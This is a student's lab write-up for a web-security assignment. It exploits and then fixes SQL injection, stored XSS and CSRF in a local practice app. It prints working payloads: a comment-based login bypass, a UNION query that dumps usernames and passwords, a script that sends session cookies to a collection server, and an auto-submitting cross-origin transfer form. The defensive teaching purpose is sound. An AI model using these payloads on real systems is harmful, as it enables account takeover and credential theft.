# Assignment 4 Write-up — Hiba G. Baba

## V1 — SQL Injection

- **Exploit (login bypass):** I logged in using the username quartermaster' --  and just put anything for the password. The login code was building the SQL query by directly pasting in whatever I typed, like this: ... WHERE username = '${username}' AND password = '${password}'. My input closed the quote early, and the --  part (which is a comment in SQL) made the database ignore everything after it — including the password check. So the query ended up just checking WHERE username = 'quartermaster' with no password required at all. That let me log in as quartermaster (who has 9999 credits) without ever knowing their real password.

- **Exploit (UNION exfil):** I used zzz%' UNION SELECT id, username || ':' || password, credits FROM users --  on the search bar (GET /search). Normally the search query only returns 3 columns (id, title, price). Since my input wasn't being sanitized, I could break out of the search query and glue on a second query using UNION SELECT that also returns 3 columns — but this time pulling from the users table instead. That let me dump every user's username and password straight through the search results, including quartermaster's real password.

- **Fix:** I fixed both spots by switching from string concatenation to parameterized queries using ? placeholders. Now /login runs SELECT * FROM users WHERE username = ? and /search runs SELECT id, title, price FROM items WHERE title LIKE ?. The database treats whatever goes into the ? as pure data, not as part of the SQL command, so no matter what someone types in, it can't change the query's logic anymore.

  **Bonus:** I also hashed all passwords with bcrypt when accounts are created/seeded, and check logins with bcrypt.compareSync instead of comparing plaintext. So even the database itself never stores a readable password.

## V2 — Stored XSS

- **Exploit:** I posted this as a comment on /item/1: <script>fetch('http://localhost:8000/steal?c='+encodeURIComponent(document.cookie))</script>. The code that displays comments (renderItem()) was just dropping the comment text straight into the page without escaping it, so my <script> tag didn't just show up as text, it actually ran as real JavaScript for anyone who viewed that item, not just me. And since the session cookie didn't have the HttpOnly flag, that script could read document.cookie and send it off to a server I controlled, basically stealing whoever's logged in's session.

- **Fix:** Comments now get passed through the existing esc() function before being shown, which turns characters like < and > into harmless text symbols instead of real HTML tags. So now if someone tries the same payload, it just shows up as plain text on the page instead of running. I also added a Content-Security-Policy header to every response, and turned on httpOnly and sameSite: 'strict' for the session cookie.

- **Why CSP still matters even with correct escaping:** CSP is basically a backup layer. Even if I (or someone working on this later) accidentally missed escaping something somewhere else in the app, the CSP header tells the browser "only run scripts that come from this site itself", so an injected <script> tag still wouldn't be allowed to run. It's a safety net in case the main fix has a gap somewhere.

## V3 — CSRF

- **Exploit:** I built csrf-poc.html, a page hosted on a totally different origin (localhost:9000) with a hidden form that points at http://localhost:3000/wallet/transfer and a script that auto-submits it the moment the page loads. The transfer endpoint was only checking the sid cookie to figure out who was sending the request, and browsers automatically attach cookies based on where the request is going, not where it's coming from. So all it took was getting a logged-in victim to open my page, and their credits got moved without them clicking anything or even realizing it happened.

- **Fix:** Now, when someone logs in, the server generates a random 32-byte token and saves it to their session. That token gets embedded as a hidden _csrf field in the real transfer form on the wallet page. When a transfer request comes in, the server checks that the submitted token matches the one saved for that session (using crypto.timingSafeEqual so it can't be guessed via timing tricks), if it doesn't match, the request gets rejected with a 403. I also set sameSite: 'strict' on the cookie, so it won't even get sent along on cross-site requests in the first place.

- **Why the attacker can't forge a valid token:** the token only lives on the server and inside the real wallet page's HTML, so the attacker's page has no way to read that HTML because of the browser's same-origin policy, so they can't steal or predict it. And gusessing a random 256 bit value by brute force just isn't realistic.

## Time spent

I spent about 3 hours total. Most of that time actually went into testing each exploit carefully against the unpatched app first, making sure the payload really worked start to finish (including setting up a "victim" browser session for the XSS cookie theft) before I touched any of the fix code. Then after each fix, I re tested everything again to make sure normal login, search, commenting, and transfers still worked like they should.

Note to grader: thank you for all of your help this semester and efforts grading my assignments and our classes, hope you have a fantastic summer!!